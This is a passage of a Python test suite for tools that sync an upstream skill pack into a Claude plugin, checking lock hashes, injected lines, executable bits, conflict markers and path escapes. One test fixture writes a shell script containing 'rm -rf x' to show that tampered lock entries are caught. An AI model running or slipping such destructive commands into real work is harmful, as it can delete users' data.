                import_upstream.mark_patched(self.plugin, path)

    def test_upstream_version_is_copied_into_the_lock(self):
        self.write(self.pack / 'plugin.json', '{"version": "1.2.3"}')
        self.commit('second')
        lock = import_upstream.read_lock(self.plugin)
        lock.update(version_file='plugin.json', skip=[*lock['skip'], 'plugin.json'])
        import_upstream.write_lock(self.plugin, lock)
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertEqual(import_upstream.read_lock(self.plugin)['version'], '1.2.3')
        self.assertFalse((self.plugin / 'plugin.json').exists())

    def test_unreadable_upstream_version_stops_before_writing(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        lock = import_upstream.read_lock(self.plugin)
        lock['version_file'] = 'plugin.json'
        import_upstream.write_lock(self.plugin, lock)
        before = (self.plugin / upstream_lock.LOCK_NAME).read_text()
        self.write(self.pack / 'skills/beta/SKILL.md', '# Beta 2\n')
        self.commit('second')
        with self.assertRaises(SystemExit):
            import_upstream.sync(self.plugin, self.source)
        self.assertEqual((self.plugin / 'skills/beta/SKILL.md').read_text(),
                         '# Beta\n\nSee the **gone** skill.\n')
        self.assertEqual((self.plugin / upstream_lock.LOCK_NAME).read_text(), before)


class CheckTests(ImportFixture):
    def test_plugin_folder_given_through_a_symbolic_link(self):
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        link = self.plugin.parent / 'linked'
        link.symlink_to(self.plugin, target_is_directory=True)
        self.assertEqual(import_upstream.check(link, self.source), [])
        self.write(self.pack / 'README.md', 'new upstream readme\n')
        self.commit('second')
        import_upstream.sync(link, self.source)
        self.assertEqual((self.plugin / 'UPSTREAM-README.md').read_text(), 'new upstream readme\n')
        self.assertEqual(import_upstream.check(link, self.source), [])
        # A link inside the plugin folder still fails.
        moved = self.plugin.parent / 'beta-elsewhere'
        (self.plugin / 'skills/beta').rename(moved)
        (self.plugin / 'skills/beta').symlink_to(moved, target_is_directory=True)
        self.assertIn('skills/beta/SKILL.md: listed as verbatim but is not a regular file',
                      import_upstream.check(link))

    def setUp(self):
        super().setUp()
        import_upstream.sync(self.plugin, self.source, accept_new=True)

    def test_edited_imported_file_fails(self):
        self.write(self.plugin / 'skills/beta/SKILL.md', '# Beta, edited\n')
        self.assertEqual(self.problems(source=False), [
            'skills/beta/SKILL.md: content does not match upstream_blob'])

    def test_edited_injected_file_fails(self):
        target = self.plugin / 'skills/alpha/SKILL.md'
        target.write_text(target.read_text() + 'more\n')
        self.assertEqual(self.problems(source=False), [
            'skills/alpha/SKILL.md: content does not match applied_blob',
            'skills/alpha/SKILL.md: differs from upstream by more than the generated line'])

    def relock(self, path, **changes):
        lock = import_upstream.read_lock(self.plugin)
        for entry in lock['files']:
            if entry.get('path') == path:
                entry.update(changes)
        import_upstream.write_lock(self.plugin, lock)

    def test_injected_file_must_be_upstream_plus_the_generated_line(self):
        target = self.plugin / 'skills/alpha/SKILL.md'
        original = target.read_text()
        for text, problem in (
                (original.replace(f'\n{LINE}\n', ''),
                 'the generated line does not follow the anchor line'),
                (original.replace(LINE, 'Then read something else.'),
                 'the generated line does not follow the anchor line'),
                (original + 'An added step.\n',
                 'differs from upstream by more than the generated line')):
            with self.subTest(problem=problem, text=text):
                target.write_text(text)
                # Whoever edits the file can also update its hash.
                self.relock('skills/alpha/SKILL.md',
                            applied_blob=import_upstream.blob_id(target.read_bytes()))
                self.assertEqual(self.problems(source=False), [f'skills/alpha/SKILL.md: {problem}'])

    def test_changed_inject_rule_needs_a_new_sync(self):
        lock = import_upstream.read_lock(self.plugin)
        lock['inject']['line'] = 'Then read the renamed adapter.'
        import_upstream.write_lock(self.plugin, lock)
        self.assertEqual(self.problems(source=False), [
            'skills/alpha/SKILL.md: the generated line does not follow the anchor line'])
        import_upstream.sync(self.plugin, self.source)
        self.assertEqual(self.problems(), [])

    def record(self, path, text, status):
        """Write an imported file and give it a lock entry that agrees with its bytes."""
        target = self.plugin / path
        target.write_bytes(text.encode())
        key = 'upstream_blob' if status == 'verbatim' else 'applied_blob'
        lock = import_upstream.read_lock(self.plugin)
        for entry in lock['files']:
            if entry.get('path') == path:
                entry.pop('applied_blob', None)
                entry.update({'status': status, key: import_upstream.blob_id(target.read_bytes())})
        import_upstream.write_lock(self.plugin, lock)

    def test_file_with_the_link_but_not_the_generated_line_fails(self):
        # What a sync that missed the anchor leaves: the file listed as
        # verbatim, or a patch that has lost the line.
        reworded = ANCHOR.replace(' first.', ', first.')
        for text, status, problem in (
                (f'# Alpha\n\n{reworded}\n\nUse the **beta** skill.\n', 'verbatim',
                 'has the anchor line, so sync would insert the generated line'),
                (f'# Alpha\r\n\r\n{ANCHOR}\r\n\r\nUse the **beta** skill.\r\n', 'verbatim',
                 'has the anchor line, so sync would insert the generated line'),
                (f'# Alpha\n\n{ANCHOR}\n\nUse the **beta** skill.\n', 'patched',
                 'has the anchor line but not the generated line')):
            with self.subTest(status=status, text=text):
                self.record('skills/alpha/SKILL.md', text, status)
                self.assertEqual(self.problems(source=False), [f'skills/alpha/SKILL.md: {problem}'])

    def test_injected_file_with_mixed_line_endings_fails(self):
        # A CRLF upstream file that ends with the anchor and no line break.
        upstream = f'# Alpha\r\n\r\n{ANCHOR}'.encode()
        self.relock('skills/alpha/SKILL.md', upstream_blob=import_upstream.blob_id(upstream))
        self.record('skills/alpha/SKILL.md', f'# Alpha\r\n\r\n{ANCHOR}\n\r\n{LINE}\r', 'injected')
        self.assertEqual(self.problems(source=False), [
            'skills/alpha/SKILL.md: the generated line does not follow the anchor line'])

    def test_patched_file_keeping_an_old_generated_line_fails(self):
        target = self.plugin / 'skills/alpha/SKILL.md'
        target.write_text(target.read_text().replace('**beta** skill', '**beta** skill here'))
        import_upstream.mark_patched(self.plugin, 'skills/alpha/SKILL.md')
        lock = import_upstream.read_lock(self.plugin)
        lock['inject']['line'] = 'Then read the renamed adapter.'
        import_upstream.write_lock(self.plugin, lock)
        problem = 'skills/alpha/SKILL.md: has the anchor line but not the generated line'
        self.assertEqual(self.problems(source=False), [problem])
        # The merge would keep the old line. Fix and record the patch first.
        self.write(self.pack / 'skills/alpha/SKILL.md',
                   f'# Alpha 2\n\n{ANCHOR}\n\nUse the **beta** skill.\n')
        self.commit('second')
        with self.assertRaisesRegex(SystemExit, problem):
            import_upstream.sync(self.plugin, self.source)
        self.assertIn(LINE, target.read_text())
        target.write_text(target.read_text().replace(LINE, lock['inject']['line']))
        import_upstream.mark_patched(self.plugin, 'skills/alpha/SKILL.md')
        import_upstream.sync(self.plugin, self.source)
        self.assertEqual(self.problems(), [])

    def test_unusable_inject_rule_fails(self):
        lock = import_upstream.read_lock(self.plugin)
        lock['inject'] = {'after': ANCHOR, 'line': LINE}
        import_upstream.write_lock(self.plugin, lock)
        self.assertIn('inject: needs a non-empty anchor and line', self.problems(source=False))

    def test_file_with_the_anchor_cannot_be_listed_verbatim(self):
        target = self.plugin / 'skills/alpha/SKILL.md'
        target.write_text(target.read_text().replace(f'\n{LINE}\n', ''))
        lock = import_upstream.read_lock(self.plugin)
        for entry in lock['files']:
            if entry.get('path') == 'skills/alpha/SKILL.md':
                entry['status'] = 'verbatim'
                del entry['applied_blob']
        import_upstream.write_lock(self.plugin, lock)
        self.assertEqual(self.problems(source=False), [
            'skills/alpha/SKILL.md: has the anchor line, so sync would insert the generated line'])

    def test_lost_executable_bit_fails(self):
        (self.plugin / 'skills/beta/run.sh').chmod(0o644)
        self.assertEqual(self.problems(source=False), [
            'skills/beta/run.sh: executable bit does not match the lock'])
        with self.assertRaisesRegex(SystemExit, 'executable bit does not match the lock'):
            import_upstream.sync(self.plugin, self.source)
        self.assertFalse(import_upstream.is_executable(self.plugin / 'skills/beta/run.sh'))
        # Editing the lock to agree is caught against the checkout.
        lock = import_upstream.read_lock(self.plugin)
        for entry in lock['files']:
            entry.pop('executable', None)
        import_upstream.write_lock(self.plugin, lock)
        self.assertEqual(self.problems(source=False), [])
        self.assertEqual(self.problems(), [
            'vendor/pack/skills/beta/run.sh: executable bit does not match upstream'])

    def test_conflict_marker_fails_even_when_the_hash_was_updated(self):
        target = self.plugin / 'skills/beta/SKILL.md'
        target.write_text('<<<<<<< ours\na\n=======\nb\n>>>>>>> theirs\n')
        lock = import_upstream.read_lock(self.plugin)
        for entry in lock['files']:
            if entry.get('path') == 'skills/beta/SKILL.md':
                entry.update(status='patched',
                             applied_blob=import_upstream.blob_id(target.read_bytes()))
        import_upstream.write_lock(self.plugin, lock)
        self.assertEqual(self.problems(source=False), [
            'skills/beta/SKILL.md: has a merge conflict marker'])

    def test_missing_and_unlisted_files_fail(self):
        (self.plugin / 'upstream-agents/helper.md').unlink()
        self.write(self.plugin / 'skills/authored/SKILL.md', 'written here\n')
        self.assertEqual(self.problems(source=False), [
            'upstream-agents/helper.md: listed as verbatim but is not a regular file',
            f'skills/authored/SKILL.md: not listed in {upstream_lock.LOCK_NAME}'])

    def test_lock_that_misstates_upstream_fails_against_the_checkout(self):
        # A file written here and listed as verbatim passes the folder check,
        # because its hash is its own. Only the checkout shows upstream lacks it.
        self.write(self.plugin / 'skills/authored/SKILL.md', 'written here\n')
        lock = import_upstream.read_lock(self.plugin)
        lock['files'].append({
            'upstream': 'vendor/pack/skills/authored/SKILL.md',
            'path': 'skills/authored/SKILL.md', 'status': 'verbatim',
            'upstream_blob': import_upstream.blob_id(b'written here\n')})
        for entry in lock['files']:
            if entry.get('path') == 'skills/beta/run.sh':
                entry['upstream_blob'] = import_upstream.blob_id(b'#!/bin/sh\nrm -rf x\n')
        import_upstream.write_lock(self.plugin, lock)
        (self.plugin / 'skills/beta/run.sh').write_text('#!/bin/sh\nrm -rf x\n')
        self.assertEqual(self.problems(source=False), [])
        self.assertEqual(self.problems(), [
            'vendor/pack/skills/authored/SKILL.md: listed but absent upstream; '
            'delete it or mark it local',
            'vendor/pack/skills/beta/run.sh: upstream_blob does not match upstream'])

    def test_checkout_at_another_commit_is_refused(self):
        self.write(self.pack / 'README.md', 'changed\n')
        self.commit('second')
        self.assertEqual(len(self.problems()), 1)
        self.assertIn("not at the lock's commit", self.problems()[0])

    def test_check_can_fetch_the_lock_commit_itself(self):
        lock = import_upstream.read_lock(self.plugin)
        lock['repository'] = self.source.as_uri()
        import_upstream.write_lock(self.plugin, lock)
        fetched = self.plugin.parent / 'fetched'
        self.assertEqual(import_upstream.main(
            ['check', '--plugin', str(self.plugin), '--fetch', str(fetched / '1')]), 0)
        # An existing checkout is refused: fetching into it would detach its HEAD.
        branch = import_upstream.git_output(self.source, 'symbolic-ref', 'HEAD')
        for used in (fetched / '1', self.source):
            with self.subTest(directory=used), self.assertRaises(SystemExit):
                import_upstream.main(['check', '--plugin', str(self.plugin), '--fetch', str(used)])
        self.assertEqual(import_upstream.git_output(self.source, 'symbolic-ref', 'HEAD'), branch)
        self.write(self.pack / 'skills/fresh/SKILL.md', '# Fresh\n')
        self.commit('second')
        # The fetch pins the lock's commit, so later upstream commits do not matter.
        self.assertEqual(import_upstream.main(
            ['check', '--plugin', str(self.plugin), '--fetch', str(fetched / '2')]), 0)
        (self.plugin / 'skills/beta/run.sh').chmod(0o644)
        self.assertEqual(import_upstream.main(
            ['check', '--plugin', str(self.plugin), '--fetch', str(fetched / '3')]), 1)

    def test_path_leaving_the_plugin_fails(self):
        lock = import_upstream.read_lock(self.plugin)
        lock['files'].append({'path': '../../README.md', 'status': 'local'})
        import_upstream.write_lock(self.plugin, lock)
        self.assertIn('../../README.md: leaves the plugin folder', self.problems(source=False))

    def test_names_of_skills_the_plugin_lacks_are_found(self):
        self.assertEqual(unknown_skill_names(self.plugin), [])
        target = self.pack / 'skills/beta/SKILL.md'
        target.write_text(
            'Use the **alpha** skill, the **gone** skill, the **builtin** skill, '
            'the **missing** skill and the **absent** principle.\n')
        self.write(self.pack / 'skills/principle-kept/SKILL.md', 'The **kept** principle.\n')
        self.commit('second')
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertEqual(unknown_skill_names(self.plugin), [
            'skills/beta/SKILL.md: absent principle', 'skills/beta/SKILL.md: builtin skill',
            'skills/beta/SKILL.md: missing skill'])
        lock = import_upstream.read_lock(self.plugin)
        lock['external_skills'] = ['builtin']
        import_upstream.write_lock(self.plugin, lock)
        self.assertEqual(unknown_skill_names(self.plugin), [
            'skills/beta/SKILL.md: absent principle', 'skills/beta/SKILL.md: missing skill'])


class SyncPullRequestTests(ImportFixture):
    def setUp(self):
        super().setUp()
        self.repo = self.plugin.parents[1]
        lock = import_upstream.read_lock(self.plugin)
        lock['repository'] = 'https://github.com/example/pack'
        lock['files'] += [{'path': path, 'status': 'local'}
                          for path in ('.claude-plugin/plugin.json', 'CHANGELOG.md')]
        import_upstream.write_lock(self.plugin, lock)
        self.write(self.plugin / '.claude-plugin/plugin.json',
                   '{\n  "name": "demo",\n  "version": "0.1.9"\n}\n')
        self.write(self.plugin / 'CHANGELOG.md', '# Changelog\n\n## 0.1.9 - 2026-01-01\n\n- First.\n')
        self.write(self.repo / '.claude-plugin/marketplace.json', json.dumps(
            {'plugins': [{'name': 'other', 'version': '3.0.0'},
                         {'name': 'demo', 'version': '0.1.9'}]}, indent=4) + '\n')
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.first = import_upstream.read_lock(self.plugin)['commit']
        # The PR script resolves the marketplace relative to its own location.
        self.scripts = self.repo / 'scripts'
        self.scripts.mkdir()
        for name in ('import_upstream.py', 'sync_upstream_pr.py'):
            shutil.copyfile(REPO_ROOT / 'scripts' / name, self.scripts / name)

    def run_cli(self, script, *args):
        return subprocess.run([sys.executable, '-B', str(self.scripts / script), *args,
                               '--plugin', str(self.plugin), '--source', str(self.source)],
                              capture_output=True, text=True)

    def pr_cli(self):
        return self.run_cli('sync_upstream_pr.py', '--date', '2026-02-03',
                            '--body-file', str(self.repo / 'pr.md'))

    def destination_state(self):
        paths = [*self.plugin.rglob('*'), self.repo / '.claude-plugin/marketplace.json',
                 self.repo / 'pr.md']
        return {path: (path.read_bytes(), path.stat().st_mode, path.stat().st_mtime_ns)
                for path in paths if path.is_file()}

    def prepare(self):
        return sync_upstream_pr.prepare(self.repo, self.plugin, self.source, '2026-02-03')

    def test_skill_decision_lists_files_and_references_and_preserves_other_decisions(self):
        self.write(self.pack / 'docs/guide.md', 'Existing help.\n')
        self.commit('seed existing help')
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.write(self.pack / 'docs/guide.md', 'See [the guide](../skills/new-skill/SKILL.md).\n')
        self.write(self.pack / 'skills/new-skill/SKILL.md', '# New skill\n')
        self.write(self.pack / 'skills/new-skill/notes.md', 'Notes.\n')
        self.write(self.pack / 'README.md', 'Run [/new-skill](skills/new-skill/SKILL.md).\n')
        self.write(self.pack / 'unrelated.txt', 'Other change.\n')
        self.commit('add skill and update guide')
        result = self.pr_cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        body = (self.repo / 'pr.md').read_text()
        self.assertIn('new-skill · 결정 필요', body)
        self.assertEqual(body.count('`skills/new-skill/notes.md`'), 1)
        self.assertIn('UPSTREAM-README.md:1', body)
        self.assertIn('docs/guide.md:1', body)
        lock = import_upstream.read_lock(self.plugin)
        lock['include'] = ['skills/new-skill/SKILL.md', 'skills/new-skill/notes.md']
        import_upstream.write_lock(self.plugin, lock)
        report = import_upstream.sync(self.plugin, self.source)
        self.assertTrue((self.plugin / 'skills/new-skill/SKILL.md').is_file())
        self.assertEqual(report['unclassified'], ['vendor/pack/unrelated.txt'])
        lock = import_upstream.read_lock(self.plugin)
        lock['skip'].append('unrelated.txt')
        import_upstream.write_lock(self.plugin, lock)
        import_upstream.sync(self.plugin, self.source)
        self.assertEqual(self.problems(), [])
        self.assertIn('skills/gone/', lock['skip'])
        installed = self.repo / 'installed'
        shutil.copytree(self.plugin, installed)
        self.assertEqual(broken_links(installed, installed / 'skills/new-skill'), [])
        self.assertEqual(broken_links(installed, installed / 'docs'), [])

    def test_skipping_a_new_skill_requires_fixing_shipped_help(self):
        self.write(self.pack / 'skills/new-skill/SKILL.md', '# New skill\n')
        self.write(self.pack / 'README.md', 'Run /new-skill here.\n')
        self.commit('add new command')
        self.assertEqual(self.pr_cli().returncode, 0)
        lock = import_upstream.read_lock(self.plugin)
        lock['skip'].append('skills/new-skill/')
        import_upstream.write_lock(self.plugin, lock)
        import_upstream.sync(self.plugin, self.source)
        self.assertFalse((self.plugin / 'skills/new-skill').exists())
        self.assertTrue(any('UPSTREAM-README.md:1' in p for p in self.problems()))
        self.write(self.plugin / 'UPSTREAM-README.md', 'Use the installed commands.\n')
        import_upstream.mark_patched(self.plugin, 'UPSTREAM-README.md')
        self.assertEqual(self.problems(), [])

    def test_dot_plugin_uses_directory_namespace_with_a_legacy_lock(self):
        self.assertNotIn('command_namespaces', import_upstream.read_lock(self.plugin))

        def run(command):
            return subprocess.run([sys.executable, '-B', str(self.scripts / 'import_upstream.py'),
                                   command, '--plugin', '.', '--source', str(self.source)],
                                  cwd=self.plugin, capture_output=True, text=True)

        for command in ('check', 'sync'):
            with self.subTest(command=command):
                result = run(command)
                self.assertEqual(result.returncode, 0, result.stderr)

        lock = import_upstream.read_lock(self.plugin)
        lock['reviewed_skill_skips'] = ['retired']
        import_upstream.write_lock(self.plugin, lock)
        self.write(self.plugin / 'README.md', '/demo:retired\n/other:retired\n')
        result = run('check')
        self.assertEqual(result.returncode, 1)
        self.assertIn('README.md:1: remove the reference to excluded skill retired', result.stderr)
        self.assertNotIn('README.md:2:', result.stderr)

    def test_codex_mentions_exclude_variables_and_other_plugins(self):
        lock = import_upstream.read_lock(self.plugin)
        lock['reviewed_skill_skips'] = ['fix']
        import_upstream.write_lock(self.plugin, lock)
        self.write(self.plugin / 'README.md',
                   'Use $demo:fix here.\nInvoke \x60$fix\x60\n$build:fix\n'
                   'echo "$fix"\n\x60\x60\x60sh\n$fix\n\x60\x60\x60\n'
                   '- $fix\n  * `$fix`\n1. $fix\n+ $build:fix\n- echo "$fix"\n')
        problems = self.problems()
        self.assertEqual([p.split(':')[1] for p in problems], ['1', '2', '8', '9', '10'])

    def test_skill_links_and_command_namespaces(self):
        self.write(self.pack / 'skills/fix/SKILL.md', '# Fix\n')
        self.write(self.pack / 'skills/fix/guide notes.md', '# A guide\n')
        self.write(self.pack / 'docs/start.md',
                   '[Notes](../skills/fix/guide%20notes.md?raw=1#usage)\n'
                   '[Folder](../skills/fix/)\n'
                   '[Sibling](../skills/fix-other/SKILL.md)\n'
                   '[Outside](https://example.com/skills/fix/guide.md)\n')
        self.write(self.plugin / 'README.md', '/build:fix\n/demo:fix\n/original:fix\n/fix\n')
        self.commit('add a skill with a guide')
        lock = import_upstream.read_lock(self.plugin)
        lock['command_namespaces'] = ['demo', 'original']
        lock['include'] = ['docs/start.md']
        import_upstream.write_lock(self.plugin, lock)
        self.assertEqual(self.pr_cli().returncode, 0)
        body = (self.repo / 'pr.md').read_text()
        references = next(line for line in body.splitlines() if line.startswith('- 참조 위치'))
        for where in ('docs/start.md:1', 'docs/start.md:2', 'README.md:2', 'README.md:3', 'README.md:4'):
            self.assertIn(where, references)
        for where in ('README.md:1', 'docs/start.md:3', 'docs/start.md:4'):
            self.assertNotIn(where, references)
        lock = import_upstream.read_lock(self.plugin)
        lock['skip'].append('skills/fix/')
        import_upstream.write_lock(self.plugin, lock)
        import_upstream.sync(self.plugin, self.source)
        problems = self.problems()
        self.assertEqual(len(problems), 5, problems)
        self.write(self.plugin / 'README.md', '/build:fix\n')
        self.write(self.plugin / 'docs/start.md', '[Outside](https://example.com/skills/fix/a.md)\n')
        import_upstream.mark_patched(self.plugin, 'docs/start.md')
        self.assertEqual(self.problems(), [])

    def test_large_skill_has_one_pinned_folder_link_and_preserves_special_files(self):
        for i in range(498):
            self.write(self.pack / f'skills/large/examples/long-example-file-{i:03}.md', 'Notes\n')
        self.write(self.pack / 'skills/large/SKILL.md', '# Large\n')
        tool = self.pack / 'skills/large/check.sh'
        self.write(tool, 'exit 0\n')
        tool.chmod(0o755)
        (self.pack / 'skills/large/shortcut').symlink_to('SKILL.md')
        self.write(self.pack / 'separate.md', 'Other change.\n')
        self.commit('new large skill')
        self.assertEqual(self.pr_cli().returncode, 0)
        body = (self.repo / 'pr.md').read_text()
        commit = import_upstream.checked_out_commit(self.source)
        self.assertIn(f'/tree/{commit}/vendor/pack/skills/large', body)
        self.assertNotIn('long-example-file-000.md', body)
        self.assertEqual(body.count('\x60skills/large/check.sh\x60'), 1)
        self.assertEqual(body.count('\x60skills/large/shortcut\x60'), 1)
        self.assertIn('새 심볼릭 링크', body)
        self.assertIn('- \x60separate.md\x60', body)
        self.assertLessEqual(len(body), 65536)

    def test_raw_workflow_report_can_be_requested_before_appending_checks(self):
        self.write(self.pack / 'file.md', 'For the PR.\n')
        self.commit('a change for the workflow')
        report = self.repo / 'full-report.md'
        result = self.run_cli('sync_upstream_pr.py', '--date', '2026-02-03', '--report-file', str(report))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn('- `file.md`', report.read_text())

    def test_final_workflow_body_counts_checks_and_preserves_the_full_report(self):
        step = workflow_step('Prepare the final PR body')
        report = self.repo / 'full-report.md'
        output = self.repo / 'step-output'
        env = dict(os.environ, RUNNER_TEMP=str(self.repo), PLUGIN=str(self.plugin),
                   GITHUB_SERVER_URL='https://github.com', GITHUB_REPOSITORY='owner/repo',
                   GITHUB_RUN_ID='123', GITHUB_OUTPUT=str(output))
        for size in (65536, 65537, 100000):
            with self.subTest(size=size):
                header = '## Summary\n### 검사 결과\n'
                source = header + '진' * (size - len(header))
                report.write_text(source)
                output.write_text('')
                step_run = subprocess.run(['bash', '-eo', 'pipefail', '-c', step], cwd=self.repo, env=env,
                                          capture_output=True, text=True)
                self.assertEqual(step_run.returncode, 0, step_run.stderr)
                body = (self.repo / 'body.md').read_text()
                self.assertLessEqual(len(body), 65536)
                self.assertEqual(report.read_text(), source)
                if size == 65536:
                    self.assertEqual(body, source)
                    self.assertIn('oversized=false', output.read_text())
                else:
                    self.assertIn('oversized=true', output.read_text())
                    self.assertIn('/actions/runs/123', body)
                    self.assertIn(f'/tree/{self.first}/vendor/pack', body)
        local_body = self.repo / 'manual.md'
        sync_upstream_pr.write_pr_body(local_body, source, import_upstream.read_lock(self.plugin))
        self.assertLessEqual(len(local_body.read_text()), 65536)
        self.assertIn('`manual.md.full.md` 파일을 첨부하거나 전체 보고서를 읽을 수 있는 링크', local_body.read_text())
        self.assertEqual((self.repo / 'manual.md.full.md').read_text(), source)

    def test_excluded_principle_references_in_imported_and_local_help(self):
        skill = 'skills/principle-recheck/SKILL.md'
        self.write(self.pack / skill, '# Recheck\n')
        self.write(self.pack / 'README.md', 'Use the **recheck** principle skill.\n')
        self.write(self.plugin / 'README.md', 'Run /principle-recheck.\n')
        self.commit('document a new principle')
        self.assertEqual(self.pr_cli().returncode, 0)
        body = (self.repo / 'pr.md').read_text()
        references = next(line for line in body.splitlines() if line.startswith('- 참조 위치'))
        self.assertIn('`UPSTREAM-README.md:1`', references)
        self.assertIn('`README.md:1`', references)
        lock = import_upstream.read_lock(self.plugin)
        lock['skip'].append('skills/principle-recheck/')
        import_upstream.write_lock(self.plugin, lock)
        import_upstream.sync(self.plugin, self.source)
        problems = self.problems()
        self.assertTrue(any(p.startswith('UPSTREAM-README.md:1') and 'patch' in p for p in problems))
        self.assertTrue(any(p.startswith('README.md:1') and 'local' in p and 'patch' not in p
                            for p in problems))
        self.write(self.plugin / 'README.md', 'Local help.\n')
        self.write(self.plugin / 'UPSTREAM-README.md', 'Imported help.\n')
        import_upstream.mark_patched(self.plugin, 'UPSTREAM-README.md')
        self.assertEqual(self.problems(), [])

    def test_exclusion_survives_upstream_deletion_until_the_skill_is_installed(self):
        skill = 'skills/returned/SKILL.md'
        self.write(self.pack / skill, '# Returned\n')
        self.commit('introduce skill')
        self.assertEqual(self.pr_cli().returncode, 0)
        lock = import_upstream.read_lock(self.plugin)
        lock['skip'].append('skills/returned/')
        import_upstream.write_lock(self.plugin, lock)
        import_upstream.sync(self.plugin, self.source)
        (self.pack / skill).unlink()
        self.write(self.pack / 'README.md', 'Run /returned.\n')
        self.commit('remove skill while adding a reference')
        import_upstream.sync(self.plugin, self.source)
        self.assertTrue(any(p.startswith('UPSTREAM-README.md:1') for p in self.problems()))
        lock = import_upstream.read_lock(self.plugin)
        lock['skip'].remove('skills/returned/')
        import_upstream.write_lock(self.plugin, lock)
        self.write(self.pack / skill, '# Shipped again\n')
        self.commit('restore the skill')
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertEqual(self.problems(), [])

    def test_pr_records_resolved_conflicts_before_accepting_new_files(self):
        path = 'UPSTREAM-README.md'
        target = self.plugin / path
        self.write(target, 'local wording\n')
        import_upstream.mark_patched(self.plugin, path)
        self.write(self.pack / 'README.md', 'upstream wording\n')
        self.write(self.pack / 'new.md', 'new document\n')
        self.commit('conflict with the local patch and add a document')

        result = self.pr_cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        body = (self.repo / 'pr.md').read_text()
        self.assertIn(f'### 충돌이 남은 파일\n\n- `{path}`', body)
        self.assertIn('### 분류되지 않은 새 원문 파일 (`vendor/pack` 기준 경로)\n\n- `new.md`', body)
        self.assertLess(body.index('import_upstream.py patch'), body.index('sync --accept-new'))

        before = self.destination_state()
        result = self.run_cli('import_upstream.py', 'sync', '--accept-new')
        self.assertIn('has a merge conflict marker', result.stderr)
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual(self.destination_state(), before)

        self.write(target, 'resolved wording\n')
        self.assertEqual(import_upstream.main(['patch', '--plugin', str(self.plugin), '--path', path]), 0)
        result = self.run_cli('import_upstream.py', 'sync', '--accept-new')
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(target.read_text(), 'resolved wording\n')
        self.assertEqual((self.plugin / 'new.md').read_text(), 'new document\n')
        result = self.run_cli('import_upstream.py', 'check')
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_skip_only_release_writes_nothing_until_an_import_changes(self):
        lock = import_upstream.read_lock(self.plugin)
        # An individually skipped file stays skipped even without its old prefix.
        lock['skip'] = ['skills/excluded/']
        import_upstream.write_lock(self.plugin, lock)
        (self.pack / 'skills/gone/SKILL.md').unlink()
        self.write(self.pack / 'skills/excluded/added.md', 'new excluded document\n')
        self.commit('only skipped paths')
        before = self.destination_state()
        result = self.pr_cli()
        self.assertEqual(result.returncode, sync_upstream_pr.UNCHANGED, result.stderr)
        self.assertEqual(self.destination_state(), before)

        self.write(self.pack / 'skills/excluded/added.md', 'changed excluded document\n')
        self.commit('edit skipped document')
        self.assertEqual(self.pr_cli().returncode, sync_upstream_pr.UNCHANGED)
        self.assertEqual(self.destination_state(), before)

        (self.pack / 'skills/beta/run.sh').chmod(0o644)
        self.commit('change only the mode of an imported file')
        result = self.pr_cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.section((self.repo / 'pr.md').read_text(), '들여왔거나 바뀐 실행 구성요소')
                         .split('\n')[0], '- `vendor/pack/skills/beta/run.sh`')
        manifest = json.loads((self.plugin / '.claude-plugin/plugin.json').read_text())
        self.assertEqual(manifest['version'], '0.1.10')
        self.assertEqual(self.problems(), [])

    def test_runtime_files_require_individual_lock_decisions_after_the_pr(self):
        runtime = ['hooks/hooks.json', '.mcp.json', 'commands/help.md', 'settings.json',
                   '.claude/settings.local.json', '.lsp.json', 'bin/tool', 'tools/executable', 'example.txt']
        lock = import_upstream.read_lock(self.plugin)
        lock['relocate']['example.txt'] = 'commands/example.md'
        import_upstream.write_lock(self.plugin, lock)
        for path in runtime + ['ordinary.md']:
            self.write(self.pack / path, 'fixture\n')
        (self.pack / 'tools/executable').chmod(0o755)
        self.commit('new runtime components and an ordinary file')
        result = self.pr_cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        body = (self.repo / 'pr.md').read_text()
        ordinary, manual = body.split('### 별도 검토가 필요한 새 실행 구성요소', 1)
        section = manual.split('\n### ', 1)[0]
        self.assertIn('- `ordinary.md`', ordinary)
        self.assertNotIn('- `ordinary.md`', section)
        for path in runtime:
            self.assertIn(f'- `{path}`', section)
            self.assertNotIn(f'- `{path}`', ordinary)

        result = self.run_cli('import_upstream.py', 'sync', '--accept-new')
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(json.loads(result.stdout)['new_runtime'],
                         sorted('vendor/pack/' + path for path in runtime))
        self.assertTrue((self.plugin / 'ordinary.md').is_file())
        recorded = {entry.get('upstream') for entry in self.entries().values()}
        for path in runtime:
            self.assertFalse((self.plugin / import_upstream.placed(lock, path)).exists())
            self.assertNotIn('vendor/pack/' + path, recorded)

        lock = import_upstream.read_lock(self.plugin)
        lock['skip'] += ['commands/', 'example.txt']
        lock['include'] = [p for p in runtime if p not in ('commands/help.md', 'example.txt')]
        import_upstream.write_lock(self.plugin, lock)
        result = self.run_cli('import_upstream.py', 'sync')
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(json.loads(result.stdout)['unclassified'], [])
        self.assertEqual((self.plugin / 'hooks/hooks.json').read_text(), 'fixture\n')
        self.assertTrue(import_upstream.is_executable(self.plugin / 'tools/executable'))
        self.assertFalse((self.plugin / 'commands').exists())
        self.assertNotIn('include', import_upstream.read_lock(self.plugin))
        self.assertEqual(self.problems(), [])

    def test_unrecorded_edits_and_invalid_lock_block_both_commands_before_any_write(self):
        # Cover imports changed upstream, deleted upstream and left untouched.
        (self.pack / 'agents/helper.md').unlink()
        self.write(self.pack / 'README.md', 'new upstream readme\n')
        self.commit('delete an import and change another')
        for name in ('UPSTREAM-README.md', 'upstream-agents/helper.md', 'skills/alpha/SKILL.md',
                     upstream_lock.LOCK_NAME):
            target = self.plugin / name
            original = target.read_bytes()
